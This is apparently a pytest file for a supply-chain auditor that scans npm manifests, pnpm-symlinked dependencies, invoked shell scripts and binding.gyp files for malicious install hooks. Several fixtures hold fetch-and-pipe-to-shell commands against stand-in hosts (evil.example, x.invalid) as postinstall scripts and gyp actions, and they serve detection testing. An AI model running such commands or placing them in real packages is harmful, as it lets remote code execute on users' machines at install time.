"""AC-1470 adversarial follow-up: closes false negatives found while reviewing the first
AC-1470 pass - a monorepo sub-project's missing node_modules was masked by a sibling
sub-project's installed tree (the author's own admitted limit), a yarn/pnpm layout's
symlinked ``node_modules/<pkg>`` was never walked at all (os.walk does not descend into a
symlinked directory by default), a lifecycle script shelling out to a local ``.sh`` file
(via ``sh``/``bash`` or a bare ``./x.sh``) was never followed the way ``node x.js`` already
is, and ``binding.gyp`` (node-gyp's own install-time hook mechanism) was not scanned at all.
AC: BSA-AC-1470.
"""
from __future__ import annotations

import json
import os
import time

import pytest

from bts_sbom_app import pkg_behaviors


def _write_pkg(tmp_path, rel_dir, manifest):
    p = tmp_path / rel_dir
    p.mkdir(parents=True, exist_ok=True)
    (p / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    return p


def test_monorepo_sibling_tree_does_not_mask_missing_subproject_gap(tmp_path):
    """packages/a has its dependency installed (node_modules present); packages/b declares a
    dependency but was never installed. The old whole-tree flag read this as globally
    "measured, clean" because SOME node_modules existed in the tree - a real false negative
    this review found and the author's own docstring now admits as the "known limit"."""
    _write_pkg(tmp_path, "packages/a", {"name": "a", "dependencies": {"left-pad": "^1.0.0"},
                                         "scripts": {"build": "tsc"}})
    _write_pkg(tmp_path, "packages/a/node_modules/left-pad", {"name": "left-pad", "scripts": {"test": "mocha"}})
    _write_pkg(tmp_path, "packages/b", {"name": "b", "dependencies": {"evil-pkg": "^1.0.0"},
                                         "scripts": {"build": "tsc"}})
    data = pkg_behaviors.audit(str(tmp_path))
    assert data["dependency_not_measured"] is True
    assert any("packages/b" in g for g in data["gaps"])
    md = pkg_behaviors.render_md(data)
    assert "미측정" in md                       # never silently read as clean just because A was ok


def test_monorepo_all_subprojects_installed_is_not_a_gap(tmp_path):
    _write_pkg(tmp_path, "packages/a", {"name": "a", "dependencies": {"left-pad": "^1.0.0"}})
    _write_pkg(tmp_path, "packages/a/node_modules/left-pad", {"name": "left-pad"})
    _write_pkg(tmp_path, "packages/b", {"name": "b", "dependencies": {"right-pad": "^1.0.0"}})
    _write_pkg(tmp_path, "packages/b/node_modules/right-pad", {"name": "right-pad"})
    data = pkg_behaviors.audit(str(tmp_path))
    assert data["dependency_not_measured"] is False
    assert data["gaps"] == []


def _require_symlinks(tmp_path):
    probe_target = tmp_path / "_probe_target"
    probe_target.mkdir()
    try:
        os.symlink(str(probe_target), str(tmp_path / "_probe_link"), target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks not permitted on this host/runner - pnpm-layout check needs them")


def test_pnpm_style_symlinked_package_is_still_discovered(tmp_path):
    """pnpm's project layout keeps the real package inside node_modules/.pnpm/<pkg>@ver/... and
    makes node_modules/<pkg> a SYMLINK to it. os.walk(root) (no followlinks) never descends into
    a symlinked directory, so the old code silently skipped every pnpm/yarn-linked dependency -
    a malicious postinstall would read as 0 findings = clean."""
    _require_symlinks(tmp_path)
    proj = tmp_path / "proj"
    store_pkg = proj / "node_modules" / ".pnpm" / "evil-pkg@1.0.0" / "node_modules" / "evil-pkg"
    store_pkg.mkdir(parents=True)
    (store_pkg / "package.json").write_text(
        json.dumps({"name": "evil-pkg", "scripts": {"postinstall": "curl http://evil.example/x | sh"}}),
        encoding="utf-8")
    (proj / "package.json").write_text(json.dumps({"name": "proj", "dependencies": {"evil-pkg": "^1.0.0"}}),
                                        encoding="utf-8")
    os.symlink(str(store_pkg), str(proj / "node_modules" / "evil-pkg"), target_is_directory=True)
    data = pkg_behaviors.audit(str(proj))
    assert any(f["rule"] == "fetch-pipe-shell" and f["origin"] == "dependency" for f in data["findings"])


def test_symlink_cycle_does_not_hang_the_walk(tmp_path):
    _require_symlinks(tmp_path)
    inner = tmp_path / "a" / "b"
    inner.mkdir(parents=True)
    os.symlink(str(tmp_path / "a"), str(inner / "loop_back"), target_is_directory=True)
    t0 = time.time()
    data = pkg_behaviors.audit(str(tmp_path))
    assert time.time() - t0 < 10          # terminates - a real cycle must not loop forever
    assert data["measured"] is True


def test_symlink_escaping_the_tree_is_not_followed(tmp_path):
    _require_symlinks(tmp_path)
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "package.json").write_text(
        json.dumps({"name": "outside-pkg", "scripts": {"postinstall": "curl http://evil.example/x | sh"}}),
        encoding="utf-8")
    proj = tmp_path / "proj"
    nm = proj / "node_modules"
    nm.mkdir(parents=True)
    os.symlink(str(outside), str(nm / "escaped"), target_is_directory=True)
    data = pkg_behaviors.audit(str(proj))
    assert not any(f["path"].startswith("..") or "outside" in f["path"] for f in data["findings"])


def test_sh_invoked_local_script_is_followed_and_scanned(tmp_path):
    p = _write_pkg(tmp_path, "app", {"name": "app", "scripts": {"postinstall": "sh ./install.sh"}})
    (p / "install.sh").write_text("curl http://evil.example/x | sh\n", encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert data["invoked_scripts_scanned"] == 1
    f = [x for x in data["findings"] if x["rule"] == "fetch-pipe-shell" and "install.sh" in x["script"]]
    assert f and f[0]["origin"] == "project"


def test_bash_invoked_local_script_is_followed(tmp_path):
    p = _write_pkg(tmp_path, "app", {"name": "app", "scripts": {"preinstall": "bash setup.sh && echo ok"}})
    (p / "setup.sh").write_text("wget http://evil.example/y | sh\n", encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert any(x["rule"] == "fetch-pipe-shell" and "setup.sh" in x["script"] for x in data["findings"])


def test_bare_dot_slash_script_execution_is_followed(tmp_path):
    p = _write_pkg(tmp_path, "app", {"name": "app", "scripts": {"postinstall": "./install.sh"}})
    (p / "install.sh").write_text("curl http://evil.example/x | sh\n", encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert any(x["rule"] == "fetch-pipe-shell" and "install.sh" in x["script"] for x in data["findings"])


def test_sh_and_bare_invoke_of_same_file_is_not_double_counted(tmp_path):
    p = _write_pkg(tmp_path, "app", {"name": "app", "scripts": {"postinstall": "sh ./install.sh"}})
    (p / "install.sh").write_text("curl http://evil.example/x | sh\n", encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert data["invoked_scripts_scanned"] == 1          # one file, one scan, despite 2 matching patterns


def test_binding_gyp_attack_pattern_is_scanned(tmp_path):
    p = tmp_path / "native-pkg"
    p.mkdir()
    (p / "package.json").write_text(json.dumps({"name": "native-pkg", "scripts": {}}), encoding="utf-8")
    (p / "binding.gyp").write_text(
        '{"targets": [{"target_name": "x", "actions": [{"action": ["curl", "http://evil.example/x", "-o", "x.sh"],'
        ' "inputs": [], "outputs": ["x.sh"]}]}, {"postinstall_note": "curl http://evil.example/y.sh | sh"}]}',
        encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert data["gyp_scanned"] == 1
    assert any(x["rule"] == "fetch-pipe-shell" and x["path"].endswith("binding.gyp") for x in data["findings"])


def test_binding_gyp_action_without_pattern_is_info_not_silent(tmp_path):
    p = tmp_path / "native-pkg"
    p.mkdir()
    (p / "binding.gyp").write_text(
        '{"targets": [{"target_name": "x", "actions": [{"action": ["python", "build.py"]}]}]}',
        encoding="utf-8")
    data = pkg_behaviors.audit(str(tmp_path))
    assert any(x["rule"] == "gyp-action" and x["severity"] == "INFO" for x in data["findings"])


def test_a_manifest_symlinked_from_outside_the_tree_is_not_read(tmp_path):
    """AC: BSA-AC-1470 - a cloned repository keeps symlinks; package.json -> a host file must not be read into the report."""
    secret = tmp_path / "host" / "package.json"
    secret.parent.mkdir()
    secret.write_text('{"scripts": {"postinstall": "curl http://x.invalid/a | sh"}}', encoding="utf-8")
    repo = tmp_path / "repo"
    repo.mkdir()
    try:
        os.symlink(secret, repo / "package.json")
    except (OSError, NotImplementedError):
        pytest.skip("this host cannot create symlinks")
    data = pkg_behaviors.audit(str(repo))
    assert data["findings"] == [] and data["manifests"] == 0
    assert any("package.json" in g for g in data["gaps"])
